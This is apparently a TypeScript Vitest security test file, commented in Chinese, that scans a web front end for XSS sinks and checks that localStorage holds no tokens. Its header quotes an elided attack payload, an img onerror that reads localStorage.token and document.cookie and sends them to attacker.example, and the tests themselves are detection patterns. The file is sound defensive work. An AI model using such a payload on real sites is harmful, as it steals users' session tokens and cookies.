import { readdirSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { describe, expect, it } from 'vitest'

// ---------------------------------------------------------------------------
// XSS 注入面清点（2026-10-31，用户真实遇到的攻击：用户端工单主题里塞
// <img src=x onerror="...localStorage.token...document.cookie...attacker.example">
// 把访客的令牌外带到攻击者站点）。
//
// 这类攻击能成立只有两条路：①把用户可控的字符串当 HTML 插进页面；②令牌放在 JS 能读到的地方，
// 让任何一处 XSS 都能拿走。这两条各由本文件的一组断言守着：
//
// ① 全站只允许两处 dangerouslySetInnerHTML，且内容都来自服务端净化过的插槽
//    （appearance 的 SanitizeHTML，读写各净化一次；见 docs 与 .claude/rules）。
//    新增第三处就失败——要么改用文本渲染，要么先证明内容不可控并在下面登记理由。
// ② 访问令牌只在内存里；localStorage 只放不含秘密的登录标志与主题。
//    cookie 是 HttpOnly + SameSite=Strict（服务端，见 auth/handler/cookie.go），前端拿不到。
// ---------------------------------------------------------------------------

// Windows 上 URL.pathname 是 /C:/...，readdir 会当成相对路径；用 fileURLToPath 换成盘符路径
const SRC = fileURLToPath(new URL('../src/', import.meta.url))

function files(dir: string): string[] {
  return readdirSync(dir, { withFileTypes: true }).flatMap((e) => {
    const p = join(dir, e.name)
    if (e.isDirectory()) return files(p)
    if (!/\.(ts|tsx)$/.test(e.name) || /\.test\.tsx?$/.test(e.name)) return []
    return [p]
  })
}

const rel = (p: string) => p.slice(SRC.length).replace(/\\/g, '/')
const read = (p: string) => readFileSync(p, 'utf8')

/** 允许出现 dangerouslySetInnerHTML 的文件，与它的内容为什么安全 */
const HTML_SINKS: Record<string, string> = {
  'customer/AuthPage.tsx': '登录页插槽 customer.login.notice，服务端 appearance 读写各净化一次',
  'customer/screens/common/Blocks.tsx': '通用插槽，同上',
}

/** 允许在 href / src 里用模板拼接的文件，与拼进去的值为什么安全 */
const HREF_TEMPLATES: Record<string, string> = {
  'ui/Region.tsx': '旗帜雪碧图：前半是打包的静态资源地址，片段是先校验过 /^[A-Z]{2}$/ 的地区代码',
}

describe('XSS · HTML 注入点', () => {
  const all = files(SRC)

  it('dangerouslySetInnerHTML 只出现在已登记的两处（都渲染净化过的插槽）', () => {
    const hits = all.filter((p) => read(p).includes('dangerouslySetInnerHTML')).map(rel)
    expect(hits.sort()).toEqual(Object.keys(HTML_SINKS).sort())
  })

  it('没有 innerHTML / outerHTML / insertAdjacentHTML / document.write 赋值', () => {
    const bad: string[] = []
    for (const p of all) {
      const code = read(p)
      // 写入类 API 一律不出现（读取 innerHTML 也会把 HTML 当字符串用，同样不在这里用）
      for (const m of code.matchAll(/\b(?:innerHTML|outerHTML|insertAdjacentHTML|document\.write)\b/g)) {
        bad.push(`${rel(p)}: ${m[0]}`)
      }
    }
    expect(bad).toEqual([])
  })

  it('没有 eval / new Function（CSP 之外的第二道口子）', () => {
    const bad = all.filter((p) => /\beval\s*\(|new\s+Function\s*\(/.test(read(p).replace(/\/\/.*$/gm, ''))).map(rel)
    expect(bad).toEqual([])
  })

  it('没有把服务端字符串拼进 href / src 的模板（javascript: 之类的入口）', () => {
    // 只挡明显的拼接：href={`...${x}`} 与 src={'javascript:' + x}；HREF_TEMPLATES 里登记的不算
    const bad: string[] = []
    for (const p of all) {
      if (rel(p) in HREF_TEMPLATES) continue
      for (const m of read(p).matchAll(/\b(?:href|src)=\{\s*[`'"][^`'"]*\$\{/g)) bad.push(`${rel(p)}: ${m[0]}`)
    }
    expect(bad).toEqual([])
  })
})

describe('XSS · 令牌不能从页面里被读走', () => {
  const all = files(SRC)

  it('localStorage 只用于登录标志、主题与最近操作时间', () => {
    const allowed = new Set(['core/snapshot-clear.ts', 'core/snapshot.ts', 'core/storage.ts', 'core/token.ts', 'core/theme.ts', 'admin/idle.ts', 'admin/scale.ts', 'admin/screens/security/access-presets.ts','customer/appearance.ts', 'customer/landing.ts', 'customer/Notices.tsx', 'customer/screens/subs/probe.ts', 'customer/screens/reseller/view-pref.ts', 'customer/screens/common/pay-launch.ts', 'customer/shop/logic.ts', 'customer/track/start.ts', 'ui/usePasswordReveal.ts'])
    // core/storage.ts 的 browserStorage() 就是 localStorage，经它读写的文件同样要登记
    const hits = all.filter((p) => /\b(localStorage|browserStorage)\b/.test(read(p))).map(rel)
    expect(hits.sort()).toEqual([...allowed].sort())
  })

  it('登录标志的值恒为 1，令牌本身不进 localStorage', () => {
    const token = read(join(SRC, 'core/token.ts'))
    // 写标志的唯一位置：setItem(hintKey, '1')
    expect(token).toContain("storage.setItem(hintKey, '1')")
    // 令牌变量只经闭包读写，没有任何一处把它写进 storage
    expect(/setItem\([^)]*token/i.test(token)).toBe(false)
    expect(/localStorage\.setItem\([^)]*token/i.test(token)).toBe(false)
  })

  it('cookie 只在服务端下发（前端不写 document.cookie）', () => {
    const bad = all.filter((p) => /document\.cookie/.test(read(p))).map(rel)
    expect(bad).toEqual([])
  })

  it('每个 localStorage 键的取值都不含秘密：登录标志是 "1"、其余是主题名与时间戳', () => {
    // 真实攻击（2026-10-31）读的正是 localStorage 与 document.cookie；这两个键都要经得起看
    const token = read(join(SRC, 'core/token.ts'))
    expect(token).toContain('pandora-${app}-session')
    expect(token).toContain("storage.setItem(hintKey, '1')")
    const theme = read(join(SRC, 'core/theme.ts'))
    expect(theme).toContain("THEME_STORAGE_KEY = 'pandora-theme'")
    expect(/setItem\(THEME_STORAGE_KEY, theme\)/.test(theme)).toBe(true)
    const scale = read(join(SRC, 'admin/scale.ts'))
    // 界面大小只存五个固定字符串里的一个
    expect(scale).toContain("SCALE_STORAGE_KEY = 'pandora-admin-scale'")
    expect(scale).toContain('setItem(SCALE_STORAGE_KEY, pref)')
    // 落地来源只存来路域名、渠道标记、邀请码与落地时刻（都是链接上公开的东西），不存完整网址
    const entry = read(join(SRC, 'customer/landing.ts'))
    expect(entry).toContain('setItem(LANDING_STORAGE_KEY, JSON.stringify(landing))')
    expect(entry).toContain("const landing: Landing = { landed_at: new Date(now).toISOString() }")
    const idle = read(join(SRC, 'admin/idle.ts'))
    // 写进去的必须是 String(last) 这样的时间戳（last 由 now() 得到，缺省 Date.now）
    expect(idle).toContain('setItem(ACTIVITY_KEY, String(last))')
    expect(idle).toContain('const now = options.now ?? Date.now')
    // 后台首屏快照只存声明了 meta.persist 的汇总查询，读出来必须过各自的 schema，令牌清空与会话被拒时整份删除
    const snapshot = read(join(SRC, 'core/snapshot-clear.ts'))
    expect(snapshot).toContain("SNAPSHOT_KEY = 'pandora-admin-snap'")
    expect(read(join(SRC, 'core/snapshot.ts'))).toContain('q.meta?.persist !== true')
    expect(/setItem\([^)]*token/i.test(snapshot)).toBe(false)
    const runtime = read(join(SRC, 'shell/runtime.tsx'))
    expect(runtime).toContain('clearSnapshot()')
    const presets = read(join(SRC, 'admin/screens/security/access-presets.ts'))
    // 访问日志的筛选预设只存名字、分段、IP、账号片段四个键（serializePresets 逐键挑），不含令牌与口令
    expect(presets).toContain("PRESETS_STORAGE_KEY = 'pandora-admin-access-presets'")
    expect(presets).toContain('setItem(PRESETS_STORAGE_KEY, serializePresets(list))')
    expect(presets).toContain('({ name: p.name, view: p.filter.view, ip: p.filter.ip, user: p.filter.user })')
  })

  it('分销分站只存这台设备下过的单：订单 id、查看凭据与列表上显示的几项，不存订阅链接', () => {
    // 分站页（customer/shop）单独下发在订阅域名或店铺域名上，不和用户端同源、没有登录态。契约要求查看凭据 token 存在本机、
    // 不进任何地址（回跳经过支付渠道）；它只能查这一张单，不是账号令牌。写入只经 saveOrder 与 updateSavedStatus 两处
    const shop = read(join(SRC, 'customer/shop/logic.ts'))
    expect(shop).toContain("ORDERS_KEY = 'pandora-shop-orders'")
    expect([...shop.matchAll(/setItem\(([^)]*)\)/g)].map((m) => m[1])).toEqual(['ORDERS_KEY, JSON.stringify(next', 'ORDERS_KEY, JSON.stringify(next'])
    expect(shop).toContain('export interface SavedOrder extends OrderRef {')
    expect(/\blink\b/.test(shop.slice(shop.indexOf('export interface SavedOrder'), shop.indexOf('function storage()')))).toBe(false)
  })

  it('用户端提醒卡只存 id：关掉的公告 id 与收起时的「o:订单 id / a:公告 id」，不含金额、正文、令牌', () => {
    const notices = read(join(SRC, 'customer/Notices.tsx'))
    const calls = (name: string) => [...notices.matchAll(new RegExp(`\\b${name}\\(((?:[^()]|\\([^()]*\\))*)\\)`, 'g'))].map((m) => m[1])
    // 存储只经 writeList 一处 setItem，写的是字符串数组
    expect(calls('setItem')).toEqual(['key, JSON.stringify(list)'])
    expect(calls('writeList').slice(1)).toEqual(['session, PARKED_KEY, list', 'local, DISMISSED_KEY, next'])
    // 关掉的公告（localStorage）：只追加公告 id，最多 50 个
    expect(notices).toContain('const next = [...dismissed.filter((d) => d !== id), id].slice(-50)')
    expect(calls('dismiss')).toEqual(['a.id'])
    // 收起的那一摞（sessionStorage）：要么清空，要么是当前这摞的键，键只由订单与公告 id 拼成
    expect(calls('park')).toEqual(['[]', 'keys'])
    expect(notices).toContain('const keys = [...pending.map((o) => `o:${o.id}`), ...critical.map((a) => `a:${a.id}`)]')
  })
})
